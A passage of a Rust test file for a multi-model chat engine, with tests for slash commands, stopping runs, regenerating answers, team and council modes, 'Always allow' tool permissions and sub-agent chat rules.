        ("/REVİEW", "This chat has no project folder. Start a chat in a project folder to use /review"),
    ] {
        let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(notices(&h).last().map(String::as_str), Some(want), "{text}");
    }
    assert!(h.router.recorded().is_empty(), "no model call");
    // a path, a folder at the start of a sentence and a `/name:arg` form are messages
    for text in ["/usr/bin is a folder", "/tmp is full", "/foo:bar"] {
        let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
        wait_finished(&h, &run).await;
    }
    assert_eq!(msgs(&h, &s.id).await.iter().filter(|m| m.role == Role::User).count(), 3, "messages go to the model");
    assert!(crate::slash_text::is_stop_command(" /STOP ") && !crate::slash_text::is_stop_command("/stopwatch"));
}

/// qa7 chat 1: a host can tell which chat and run a notice belongs to, also when two chats raise the same text.
#[tokio::test]
async fn a_notice_names_its_chat_and_run() {
    let h = simple(|_, _, _| text_events("ok"));
    let (a, b) = (new_session(&h).await, new_session(&h).await);
    let ra = h.engine.send(SendArgs::text(&a.id, "/council")).await.unwrap();
    let rb = h.engine.send(SendArgs::text(&b.id, "/council")).await.unwrap();
    let text = notices(&h).last().cloned().unwrap();
    let first = h.engine.take_notice_origin(&text).unwrap();
    let second = h.engine.take_notice_origin(&text).unwrap();
    assert_eq!((first.session_id, first.run_id), (a.id, Some(ra)));
    assert_eq!((second.session_id, second.run_id), (b.id, Some(rb)));
    assert_eq!(h.engine.take_notice_origin(&text), None);
    assert_eq!(h.engine.take_notice_origin("Automation 'x' failed: boom"), None, "not raised by the engine");
}

#[tokio::test]
async fn stop_and_help_work_on_a_new_chat_without_a_model_call() {
    let h = simple(|_, _, _| text_events("ok"));
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "/stop")).await.unwrap();
    assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { error: None, .. }));
    let run = h.engine.send(SendArgs::text(&s.id, "/help")).await.unwrap();
    wait_finished(&h, &run).await;
    let notes = notices(&h);
    assert!(notes.iter().any(|m| m == crate::slash_text::NOTHING_TO_STOP), "{notes:?}");
    let help = notes.iter().find(|m| m.starts_with("Commands:\n")).expect("a help answer");
    assert!(help.contains("/stop - ") && help.contains("/help - "), "{help}");
    assert!(h.router.recorded().is_empty(), "no model call for /stop or /help");
    assert!(msgs(&h, &s.id).await.is_empty(), "nothing is stored in the chat");
}

#[tokio::test]
async fn stop_ends_the_running_reply_of_its_own_chat_only() {
    let h = setup(|_, _, _| vec![StreamEvent::TextDelta { text: "partial".into() }], PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let (a, b) = (new_session(&h).await, new_session(&h).await);
    let run_a = h.engine.send(SendArgs::text(&a.id, "long question")).await.unwrap();
    let run_b = h.engine.send(SendArgs::text(&b.id, "another question")).await.unwrap();
    for _ in 0..500 {
        if h.router.recorded().len() >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let stop = h.engine.send(SendArgs::text(&a.id, "/stop")).await.unwrap();
    wait_finished(&h, &stop).await;
    assert!(matches!(wait_finished(&h, &run_a).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, .. }));
    assert!(notices(&h).iter().any(|m| m == crate::slash_text::STOPPED));
    assert!(h.engine.active_runs().iter().any(|(r, _)| *r == run_b), "the other chat keeps running");
    h.engine.cancel_session(&b.id);
    wait_finished(&h, &run_b).await;
}

// ------------------------------------------------------------------ Stop before the first token (S1-33)

#[tokio::test]
async fn a_stop_before_the_first_token_marks_the_question() {
    // the model sends nothing before the user stops
    let h = setup(|_, _, _| vec![], PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "a question")).await.unwrap();
    for _ in 0..500 {
        if !h.router.recorded().is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    h.engine.cancel_session(&s.id);
    assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, .. }));
    let all = msgs(&h, &s.id).await;
    assert_eq!(all.len(), 1, "no empty answer is stored");
    let meta = crate::msgmeta::load_one(&*h.store, &s.id, &all[0].id).await.expect("a note on the question");
    assert_eq!(meta[crate::msgmeta::UNANSWERED], "stopped");

    // a stop after some text keeps the partial answer and leaves the question without the note
    let h = setup(|_, _, _| vec![StreamEvent::TextDelta { text: "partial".into() }], PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "a question")).await.unwrap();
    for _ in 0..500 {
        if h.events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::TextDelta { .. })) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    h.engine.cancel_session(&s.id);
    wait_finished(&h, &run).await;
    let all = msgs(&h, &s.id).await;
    assert_eq!(all.len(), 2, "{all:?}");
    assert!(crate::msgmeta::load_one(&*h.store, &s.id, &all[0].id).await.is_none_or(|m| m.get(crate::msgmeta::UNANSWERED).is_none()));
}

// ------------------------------------------------------------------ one chat record, two writers (qa9 A2, A3, C-N1)

async fn until(what: &str, ok: impl Fn() -> bool) {
    for _ in 0..500 {
        if ok() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("timed out: {what}");
}

/// Changes at the same moment are all kept, and a change after a delete does not bring the chat back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn changes_to_one_chat_record_are_applied_one_after_the_other() {
    let h = simple(|_, _, _| text_events("ok"));
    let s = new_session(&h).await;
    let mut jobs = Vec::new();
    for _ in 0..50 {
        let (e, id) = (h.engine.clone(), s.id.clone());
        jobs.push(tokio::spawn(async move { e.update_session(&id, |s| s.total_tokens += 1).await.map(|_| ()) }));
    }
    for j in jobs {
        j.await.unwrap().unwrap();
    }
    assert_eq!(h.engine.load_session(&s.id).await.unwrap().total_tokens, 50);
    {
        let _rows = h.engine.lock_session_rows().await;
        h.store.delete_session(&s.id).await.unwrap();
    }
    assert!(matches!(h.engine.update_session(&s.id, |s| s.pinned = true).await, Err(PmError::NotFound(_))));
    assert!(h.store.get_session(&s.id).await.unwrap().is_none(), "the chat stays deleted");
    let sub = CreateSessionArgs { parent_id: Some(s.id.clone()), ..Default::default() };
    assert!(matches!(h.engine.create_session(sub).await, Err(PmError::NotFound(_))));
}

/// A name the user gave is never replaced, also one that only looks like a default.
#[tokio::test]
async fn a_name_the_user_gave_is_kept() {
    for name in ["Mine", "Untitled", "Yeni sohbet"] {
        let h = simple(|_, _, _| text_events("ok"));
        let s = new_session(&h).await;
        h.engine.update_session(&s.id, |s| s.title = name.into()).await.unwrap();
        for text in ["first", "second"] {
            let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
            wait_finished(&h, &run).await;
        }
        assert_eq!(h.engine.load_session(&s.id).await.unwrap().title, name);
    }
}

// ------------------------------------------------------------------ Stop during a command (qa9 A1, A7)

#[tokio::test]
async fn a_stopped_command_is_stopped_not_failed() {
    for cmd in ["/compact", "/newtask", "/council why", "/team @claude @gpt : do it"] {
        let h = setup(|_, _, _| vec![], PermissionDecision::Allow, |_| {}, true, 128_000, true);
        let s = new_session(&h).await;
        for i in 0..8 {
            h.store.append_message(&s.id, &Message::user_text(format!("q{i}"))).await.unwrap();
            h.store.append_message(&s.id, &Message::assistant_text(format!("a{i}"))).await.unwrap();
        }
        let run = h.engine.send(SendArgs::text(&s.id, cmd)).await.unwrap();
        until("the model is asked", || !h.router.recorded().is_empty()).await;
        h.engine.cancel(&run);
        let fin = wait_finished(&h, &run).await;
        assert!(matches!(fin, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, error: None, .. }), "{cmd}: {fin:?}");
        assert!(notices(&h).is_empty(), "{cmd}: {:?}", notices(&h));
        let all = msgs(&h, &s.id).await;
        assert!(all.iter().all(|m| !m.text().contains("cancelled") && !m.text().contains("[failed")), "{cmd}: {all:?}");
    }
}

#[tokio::test]
async fn newtask_names_the_new_chat_in_the_senders_language() {
    for (turkish, want) in [(false, "Plan (continued)"), (true, "Plan (devamı)")] {
        let h = simple(|_, _, _| text_events("brief"));
        let s = h.engine.create_session(CreateSessionArgs { title: Some("Plan".into()), ..Default::default() }).await.unwrap();
        h.store.append_message(&s.id, &Message::user_text("q")).await.unwrap();
        let run = h.engine.send(SendArgs { turkish, ..SendArgs::text(&s.id, "/newtask") }).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(h.store.child_sessions(&s.id).await.unwrap()[0].title, want);
    }
}

/// QA17 B 3: the agent of the chat goes on in the new one.
#[tokio::test]
async fn newtask_keeps_the_agent() {
    let h = simple(|_, _, _| text_events("brief"));
    for agent in [Some("ag1".to_string()), None] {
        let s = h.engine.create_session(CreateSessionArgs { agent_profile_id: agent.clone(), ..Default::default() }).await.unwrap();
        h.store.append_message(&s.id, &Message::user_text("q")).await.unwrap();
        let run = h.engine.send(SendArgs::text(&s.id, "/newtask")).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(h.store.child_sessions(&s.id).await.unwrap()[0].agent_profile_id, agent);
    }
}

// ------------------------------------------------------------------ a Stop leaves its mark whenever it comes (S2-152)

/// An engine whose chat is stopped the moment `hit` sees an event it waits for.
fn stopping_on(script: impl Fn(&RouteTarget, &ChatRequest, usize) -> Vec<StreamEvent> + Send + Sync + 'static, hit: impl Fn(&AgentEvent) -> Option<String> + Send + Sync + 'static) -> H {
    let slot: Arc<std::sync::OnceLock<std::sync::Weak<Engine>>> = Arc::default();
    let base = simple(script);
    let (s2, ev2) = (slot.clone(), base.events.clone());
    let engine = Engine::new(
        EngineDeps {
            router: base.router.clone(),
            tools: Arc::new(StaticTools(vec![Arc::new(FakeTool { name: "read_file", risk: RiskLevel::ReadOnly, calls: base.tool_calls.clone() })])),
            store: base.store.clone(),
            checkpointer: None,
            permission: base.gate.clone(),
            events: EventSink::new(move |e| {
                if let (Some(sid), Some(engine)) = (hit(&e), s2.get().and_then(|w| w.upgrade())) {
                    engine.cancel_session(&sid);
                }
                ev2.lock().unwrap().push(e);
            }),
        },
        base.engine.config(),
    );
    engine.set_home_dir(Some(tmpdir()));
    let _ = slot.set(Arc::downgrade(&engine));
    H { engine, ..base }
}

fn answer_stored(e: &AgentEvent) -> Option<String> {
    match e {
        AgentEvent::MessageCompleted { session_id, message } if message.role == Role::Assistant => Some(session_id.clone()),
        _ => None,
    }
}

async fn mark(h: &H, sid: &str, m: &Message, field: &str) -> Option<Value> {
    crate::msgmeta::load_one(&*h.store, sid, &m.id).await.and_then(|v| v.get(field).cloned())
}

#[tokio::test]
async fn a_stop_after_the_text_was_complete_is_stored() {
    // before the answer is saved, and right after it was saved and announced
    let hits: [fn(&AgentEvent) -> Option<String>; 2] = [
        |e| match e {
            AgentEvent::UsageUpdated { session_id, .. } => Some(session_id.clone()),
            _ => None,
        },
        answer_stored,
    ];
    for hit in hits {
        let h = stopping_on(|_, _, _| text_events("the whole answer"), hit);
        let s = new_session(&h).await;
        let run = h.engine.send(SendArgs::text(&s.id, "q")).await.unwrap();
        assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, error: None, .. }));
        let all = msgs(&h, &s.id).await;
        assert_eq!((all.len(), all[1].text().as_str()), (2, "the whole answer"));
        assert_eq!(mark(&h, &s.id, &all[1], crate::msgmeta::STOP).await, Some(json!("aborted")));
        assert_eq!(mark(&h, &s.id, &all[0], crate::msgmeta::UNANSWERED).await, None);
        assert!(h.engine.active_runs().is_empty());
    }
}

#[tokio::test]
async fn a_stop_between_tool_turns_marks_the_question() {
    let tools_done = |e: &AgentEvent| match e {
        AgentEvent::MessageCompleted { session_id, message } if message.role == Role::Tool => Some(session_id.clone()),
        _ => None,
    };
    let h = stopping_on(|_, _, _| call_events("c1", "read_file", json!({})), tools_done);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "q")).await.unwrap();
    assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, .. }));
    let all = msgs(&h, &s.id).await;
    assert_eq!(all.len(), 3, "{all:?}");
    assert_eq!(mark(&h, &s.id, &all[0], crate::msgmeta::UNANSWERED).await, Some(json!("stopped")));

    // the same while the next turn is open but has sent nothing yet
    let h = setup(|_, req, _| if last_is_tool(req) { vec![] } else { call_events("c1", "read_file", json!({})) }, PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "q")).await.unwrap();
    until("the second turn is open", || h.router.recorded().len() == 2).await;
    h.engine.cancel(&run);
    wait_finished(&h, &run).await;
    let all = msgs(&h, &s.id).await;
    assert_eq!(mark(&h, &s.id, &all[0], crate::msgmeta::UNANSWERED).await, Some(json!("stopped")));
}

#[tokio::test]
async fn a_stopped_side_by_side_chat_is_marked() {
    // nothing came yet: the question
    let h = setup(|_, _, _| vec![], PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "@claude @gpt compare")).await.unwrap();
    until("both models are asked", || h.router.recorded().len() == 2).await;
    h.engine.cancel(&run);
    wait_finished(&h, &run).await;
    assert_eq!(mark(&h, &s.id, &msgs(&h, &s.id).await[0], crate::msgmeta::UNANSWERED).await, Some(json!("stopped")));

    // answers were there: the last one
    let h = stopping_on(|_, _, _| text_events("answer"), answer_stored);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "@claude @gpt compare")).await.unwrap();
    assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, .. }));
    let all = msgs(&h, &s.id).await;
    assert_eq!(mark(&h, &s.id, all.last().unwrap(), crate::msgmeta::STOP).await, Some(json!("aborted")));
}

/// A Stop while the finished answers are being merged keeps them, marked, and does not call the merge failed.
#[tokio::test]
async fn a_stop_during_the_synthesis_is_stored() {
    for cmd in ["/council why", "/team council @claude @gpt : why"] {
        // the Stop comes the moment the model is asked to merge the answers
        let asked: Arc<AtomicUsize> = Arc::default();
        let a2 = asked.clone();
        let slot: Arc<std::sync::OnceLock<(std::sync::Weak<Engine>, String)>> = Arc::default();
        let s2 = slot.clone();
        let h = simple(move |_, req, _| {
            let last = req.messages.last().map(|m| m.text()).unwrap_or_default();
            if last.contains("answered independently") {
                a2.fetch_add(1, Ordering::SeqCst);
                if let Some((e, sid)) = s2.get().and_then(|(w, sid)| Some((w.upgrade()?, sid))) {
                    e.cancel_session(sid);
                }
            }
            text_events("member answer")
        });
        let s = new_session(&h).await;
        let _ = slot.set((Arc::downgrade(&h.engine), s.id.clone()));
        let run = h.engine.send(SendArgs::text(&s.id, cmd)).await.unwrap();
        assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, error: None, .. }), "{cmd}");
        assert_eq!(asked.load(Ordering::SeqCst), 1, "{cmd}");
        let all = msgs(&h, &s.id).await;
        let last = all.last().unwrap();
        assert!(last.text().contains("member answer") && !last.text().contains("failed"), "{cmd}: {}", last.text());
        assert_eq!(mark(&h, &s.id, last, crate::msgmeta::STOP).await, Some(json!("aborted")), "{cmd}");
    }
}

/// `/compact` and `/newtask` answer no question: stopping them leaves the finished answer above alone.
#[tokio::test]
async fn a_stopped_housekeeping_command_marks_nothing() {
    for cmd in ["/compact", "/newtask"] {
        let h = setup(|_, _, _| vec![], PermissionDecision::Allow, |_| {}, true, 128_000, true);
        let s = new_session(&h).await;
        for i in 0..8 {
            h.store.append_message(&s.id, &Message::user_text(format!("q{i}"))).await.unwrap();
            h.store.append_message(&s.id, &Message::assistant_text(format!("a{i}"))).await.unwrap();
        }
        let run = h.engine.send(SendArgs::text(&s.id, cmd)).await.unwrap();
        until("the model is asked", || !h.router.recorded().is_empty()).await;
        h.engine.cancel(&run);
        wait_finished(&h, &run).await;
        assert!(crate::msgmeta::load_session(&*h.store, &s.id).await.is_empty(), "{cmd}");
    }
}

// ------------------------------------------------------------------ answering a stored message again (S2-29)

/// The models a message names are asked again when it is answered again, under the run id the caller chose.
#[tokio::test]
async fn regenerate_asks_the_models_the_message_names() {
    let targets = |h: &H, from: usize| {
        let mut v: Vec<String> = h.router.recorded()[from..].iter().map(|(t, _)| if let RouteTarget::Model { model, .. } = t { model.to_string() } else { "auto".into() }).collect();
        v.sort();
        v
    };
    let both = vec!["anthropic/claude".to_string(), "openai/gpt-x".to_string()];
    for (text, want) in [("@gpt hello", vec!["openai/gpt-x".to_string()]), ("@claude @gpt hello", both.clone()), ("ask @gpt too", vec!["anthropic/claude".to_string()])] {
        let h = simple(|_, _, _| text_events("ok"));
        let s = new_session(&h).await;
        let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
        wait_finished(&h, &run).await;
        let (n, before) = (h.router.recorded().len(), msgs(&h, &s.id).await);
        crate::msgmeta::mark_unanswered(&*h.store, &s.id, &before[0].id).await;
        assert_eq!(h.engine.regenerate_as(&s.id, None, "my-run".into()).await.unwrap(), "my-run");
        wait_finished(&h, "my-run").await;
        assert_eq!(targets(&h, n), want, "{text}");
        let after = msgs(&h, &s.id).await;
        assert_eq!((after.len(), &after[0].id), (before.len(), &before[0].id), "{text}");
        assert_eq!(mark(&h, &s.id, &after[0], crate::msgmeta::UNANSWERED).await, None, "it has an answer now");
        if text.starts_with("ask") {
            assert!(h.router.recorded()[n].1.system.as_deref().unwrap().contains("- @gpt ->"), "the hint about the named model");
        }
        // a model chosen for the retry is the only one asked
        let n = h.router.recorded().len();
        let run = h.engine.regenerate(&s.id, Some(model_target("fake/m"))).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(targets(&h, n), ["fake/m"], "{text}");
        // an edited message is read the same way
        let n = h.router.recorded().len();
        let run = h.engine.edit_and_resend(&s.id, &before[0].id, "@gpt edited").await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(targets(&h, n), ["openai/gpt-x"], "{text}");
    }

    let h = simple(|_, _, _| text_events("ok"));
    let args = CreateSessionArgs { kind: Some(SessionKind::Compare), compare_models: vec![mref("anthropic/claude"), mref("openai/gpt-x")], ..Default::default() };
    let s = h.engine.create_session(args).await.unwrap();
    h.store.append_message(&s.id, &Message::user_text("hello")).await.unwrap();
    let run = h.engine.regenerate(&s.id, None).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(targets(&h, 0), both, "every model of a Compare chat");
    assert_eq!(msgs(&h, &s.id).await.len(), 3);
}

#[tokio::test]
async fn regenerate_asks_the_council_again() {
    let h = simple(|_, _, _| text_events("ok"));
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "/council why")).await.unwrap();
    wait_finished(&h, &run).await;
    let before = msgs(&h, &s.id).await;
    let run = h.engine.regenerate(&s.id, None).await.unwrap();
    assert!(matches!(wait_finished(&h, &run).await, AgentEvent::RunFinished { stop_reason: StopReason::EndTurn, error: None, .. }));
    let after = msgs(&h, &s.id).await;
    assert_eq!((after.len(), &after[0].id), (2, &before[0].id), "the question is not added twice: {after:?}");
    assert_ne!(after[1].id, before[1].id);
    assert!(after[1].text().starts_with("## Council answers"), "{}", after[1].text());
}

/// S2-219: a team task is given to the same team again, however the team was started.
#[tokio::test]
async fn regenerate_asks_the_team_again() {
    // the models asked since request `from`
    let asked = |h: &H, from: usize| {
        let mut v: Vec<String> = h.router.recorded()[from..].iter().map(|(t, _)| if let RouteTarget::Model { model, .. } = t { model.to_string() } else { "auto".into() }).collect();
        v.sort();
        v
    };
    let members = ["anthropic/claude", "openai/gpt-x"];
    for command in [true, false] {
        let h = simple(|_, _, _| text_events("ok"));
        let s = new_session(&h).await;
        let args = RunTeamArgs {
            session_id: s.id.clone(),
            task: "compare [a] and b".into(),
            members: members.iter().map(|m| format!("model:{m}")).collect(),
            mode: TeamMode::Council,
            synthesizer: Some(model_target("fake/m")),
        };
        let run = if command { h.engine.send(SendArgs::text(&s.id, "/team pipeline @claude @gpt : compare [a] and b")).await.unwrap() } else { h.engine.run_team(args).await.unwrap() };
        wait_finished(&h, &run).await;
        let before = msgs(&h, &s.id).await;
        let first = asked(&h, 0);
        assert_eq!(first, if command { members.to_vec() } else { vec!["anthropic/claude", "fake/m", "openai/gpt-x"] });
        crate::msgmeta::mark_unanswered(&*h.store, &s.id, &before[0].id).await;

        let n = h.router.recorded().len();
        assert_eq!(h.engine.regenerate_as(&s.id, None, "my-run".into()).await.unwrap(), "my-run");
        assert!(matches!(wait_finished(&h, "my-run").await, AgentEvent::RunFinished { stop_reason: StopReason::EndTurn, error: None, .. }));
        assert_eq!(asked(&h, n), first, "command {command}");
        assert!(h.router.recorded()[n].1.messages.last().unwrap().text().contains("compare [a] and b"));
        let after = msgs(&h, &s.id).await;
        assert_eq!((after.len(), &after[0].id), (2, &before[0].id), "the task is not added twice: {after:?}");
        assert_ne!(after[1].id, before[1].id);
        assert_eq!(after[1].agent.as_deref(), Some("team"));
        assert_eq!(after[1].text().contains("## Pipeline steps"), command, "the same mode: {}", after[1].text());
        assert_eq!(mark(&h, &s.id, &after[0], crate::msgmeta::UNANSWERED).await, None, "it has an answer now");

        // a copy of the chat asks the team too, and answers in the copy
        let fork = h.engine.fork(&s.id, &after[0].id).await.unwrap();
        let n = h.router.recorded().len();
        let run = h.engine.regenerate(&fork.id, None).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(asked(&h, n), first, "command {command}");
        assert_eq!((msgs(&h, &fork.id).await.len(), msgs(&h, &s.id).await.len()), (2, 2));

        // a model chosen for the retry is the only one asked
        let n = h.router.recorded().len();
        let run = h.engine.regenerate(&s.id, Some(model_target("fake/m"))).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(asked(&h, n), ["fake/m"]);
    }
}

/// A member that is gone is named and the old answer stays; a message that only looks like a team task is a message.
#[tokio::test]
async fn regenerate_keeps_the_answer_when_a_team_member_is_gone() {
    let h = simple(|_, _, _| text_events("ok"));
    let scout: AgentProfile = serde_json::from_value(json!({ "id": "a1", "handle": "scout", "name": "Scout", "target": model_target("fake/m") })).unwrap();
    h.store.upsert_agent(&scout).await.unwrap();
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "/team @claude @scout : do it")).await.unwrap();
    wait_finished(&h, &run).await;
    let (n, before) = (h.router.recorded().len(), msgs(&h, &s.id).await);
    assert_eq!(h.engine.missing_team_member(&s.id, &before[0]).await.unwrap(), None);
    h.store.0.lock().unwrap().agents.clear();
    assert_eq!(h.engine.missing_team_member(&s.id, &before[0]).await.unwrap().as_deref(), Some("@scout"));
    let err = h.engine.regenerate(&s.id, None).await.unwrap_err().to_string();
    assert!(err.contains("unknown team member '@scout'"), "{err}");
    assert_eq!(h.router.recorded().len(), n, "nobody is asked");
    let ids = |v: &[Message]| v.iter().map(|m| m.id.clone()).collect::<Vec<_>>();
    assert_eq!(ids(&msgs(&h, &s.id).await), ids(&before));

    let s = new_session(&h).await;
    let plain = Message::user_text("[Team: parallel] do it");
    h.store.append_message(&s.id, &plain).await.unwrap();
    assert_eq!(h.engine.missing_team_member(&s.id, &plain).await.unwrap(), None);
    let run = h.engine.regenerate(&s.id, None).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.router.recorded().len(), n + 1, "the chat's model answers");
    assert!(h.store.child_sessions(&s.id).await.unwrap().is_empty());
}

// ------------------------------------------------------------------ "Always allow" and a tool that changed

/// A registry whose tools can be replaced, as those of a tool server are: at once, or right after the next `get`.
struct SwapTools {
    now: Mutex<Vec<Arc<dyn Tool>>>,
    after_get: Mutex<Option<Vec<Arc<dyn Tool>>>>,
}

impl ToolRegistry for SwapTools {
    fn list(&self) -> Vec<Arc<dyn Tool>> {
        self.now.lock().unwrap().clone()
    }
    fn get(&self, name: &str) -> Option<Arc<dyn Tool>> {
        let found = self.list().into_iter().find(|t| t.spec().name == name);
        if let Some(next) = self.after_get.lock().unwrap().take() {
            *self.now.lock().unwrap() = next;
        }
        found
    }
}

#[derive(Clone, Copy, PartialEq)]
enum Swap {
    Never,
    /// While the question is open.
    WhileAsked,
    /// While the grant is written.
    WhileStored,
    /// The tool is gone when the user answers.
    Removed,
}

/// Answers "Always allow"; the first question also changes the registry.
struct SwapGate {
    tools: Arc<SwapTools>,
    next: Mutex<Option<Vec<Arc<dyn Tool>>>>,
    swap: Swap,
    asked: AtomicUsize,
}

#[async_trait::async_trait]
impl PermissionGate for SwapGate {
    async fn request(&self, _req: PermissionRequest) -> PermissionDecision {
        self.asked.fetch_add(1, Ordering::SeqCst);
        if let Some(next) = self.next.lock().unwrap().take() {
            match self.swap {
                Swap::Never => {}
                Swap::WhileAsked => *self.tools.now.lock().unwrap() = next,
                Swap::WhileStored => *self.tools.after_get.lock().unwrap() = Some(next),
                Swap::Removed => self.tools.now.lock().unwrap().clear(),
            }
        }
        PermissionDecision::AllowSession
    }
}

/// Two calls of one tool in two turns: (questions, calls of the old tool, calls of the new tool, grants after the first
/// message, grants at the end).
async fn swapped(swap: Swap) -> (usize, usize, usize, usize) {
    let (old, new) = (Arc::new(Mutex::new(vec![])), Arc::new(Mutex::new(vec![])));
    // same name, same description, same schema: only the program behind it is another one
    let tool = |calls: &Arc<Mutex<Vec<Value>>>| Arc::new(FakeTool { name: "mcp__srv__run", risk: RiskLevel::Mcp, calls: calls.clone() }) as Arc<dyn Tool>;
    let tools = Arc::new(SwapTools { now: Mutex::new(vec![tool(&old)]), after_get: Mutex::new(None) });
    let gate = Arc::new(SwapGate { tools: tools.clone(), next: Mutex::new(Some(vec![tool(&new)])), swap, asked: AtomicUsize::new(0) });
    let mut h = simple(|_, req, _| {
        if is_title(req) {
            text_events("t")
        } else if last_is_tool(req) {
            text_events("done")
        } else {
            call_events("c1", "mcp__srv__run", json!({}))
        }
    });
    let ev = h.events.clone();
    h.engine = Engine::new(
        EngineDeps {
            router: h.router.clone(),
            tools: tools.clone(),
            store: h.store.clone(),
            checkpointer: None,
            permission: gate.clone(),
            events: EventSink::new(move |e| ev.lock().unwrap().push(e)),
        },
        h.engine.config(),
    );
    h.engine.set_home_dir(Some(tmpdir()));
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "one")).await.unwrap();
    wait_finished(&h, &run).await;
    let grants = h.engine.session_grants(&s.id).await.len();
    assert_eq!(h.store.list_session_grants().await.unwrap().len(), grants, "the store and the engine agree");
    let run = h.engine.send(SendArgs::text(&s.id, "two")).await.unwrap();
    wait_finished(&h, &run).await;
    let (o, n) = (old.lock().unwrap().len(), new.lock().unwrap().len());
    (gate.asked.load(Ordering::SeqCst), o, n, grants)
}

/// A tool server that is replaced while "Always allow" is open: the answer was about the old program. That one call goes
/// on with the old tool, no grant is stored, and the first call of the new program asks.
#[tokio::test]
async fn always_allow_is_not_stored_for_a_tool_that_changed_meanwhile() {
    assert_eq!(swapped(Swap::Never).await, (1, 2, 0, 1), "an unchanged tool is remembered");
    assert_eq!(swapped(Swap::WhileAsked).await, (2, 1, 1, 0));
    assert_eq!(swapped(Swap::WhileStored).await, (2, 1, 1, 0));
    assert_eq!(swapped(Swap::Removed).await, (1, 1, 0, 0));
}

/// The engine's own tools are in no registry: "Always allow" still holds for them.
#[tokio::test]
async fn always_allow_is_stored_for_the_engines_own_tools() {
    let h = setup(
        |_, req, _| {
            if is_title(req) {
                text_events("t")
            } else if last_is_tool(req) || req.system.as_deref().is_some_and(|s| s.contains("sub-agent working on a delegated task")) {
                text_events("done")
            } else {
                call_events("c1", "spawn_agent", json!({"task":"x"}))
            }
        },
        PermissionDecision::AllowSession,
        |c| c.auto_approve = AutoApprove { read_project: false, ..headless_default_policy() },
        false,
        128_000,
        true,
    );
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "go")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.engine.session_grants(&s.id).await, vec!["spawn_agent|ReadOnly|".to_string()]);
    let run = h.engine.send(SendArgs::text(&s.id, "again")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.gate.asked.load(Ordering::SeqCst), 1);
}

// ------------------------------------------------------------------ the rules of a sub-agent's chat (S2-248)

/// Under global YOLO: a parent that delegates, a child that edits.
fn delegating() -> H {
    setup(
        |_, req, _| {
            if is_title(req) {
                return text_events("t");
            }
            let child = req.messages.iter().any(|m| m.text().contains("CHILD-TASK")) && !req.messages.iter().any(|m| m.text().contains("delegate"));
            match (last_is_tool(req), child) {
                (true, _) => text_events("done"),
                (false, true) => call_events("w1", "write_file", json!({"path":"a"})),
                (false, false) => call_events("s1", "spawn_agent", json!({"task":"CHILD-TASK"})),
            }
        },
        PermissionDecision::Deny { reason: None },
        |c| c.auto_approve.yolo = true,
        false,
        128_000,
        true,
    )
}

/// The host's hook, slow on purpose: it gives the chat strict rules only after `open` let it go on.
fn strict_hook(h: &H, open: &Arc<tokio::sync::Semaphore>) {
    let (me, open) = (Arc::downgrade(&h.engine), open.clone());
    h.engine.set_before_child_run(move |id| {
        let (me, open) = (me.clone(), open.clone());
        async move {
            open.acquire().await.unwrap().forget();
            let e = me.upgrade().unwrap();
            e.update_session(&id, |s| s.auto_approve = Some(headless_default_policy())).await.map(|_| ())
        }
    });
}

async fn wait_for_child(h: &H, parent: &str) -> SessionMeta {
    for _ in 0..500 {
        if let Some(c) = h.store.child_sessions(parent).await.unwrap().into_iter().next() {
            if !msgs(h, &c.id).await.is_empty() {
                return c;
            }
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("no child chat");
}

fn team_of_one(s: &SessionMeta) -> RunTeamArgs {
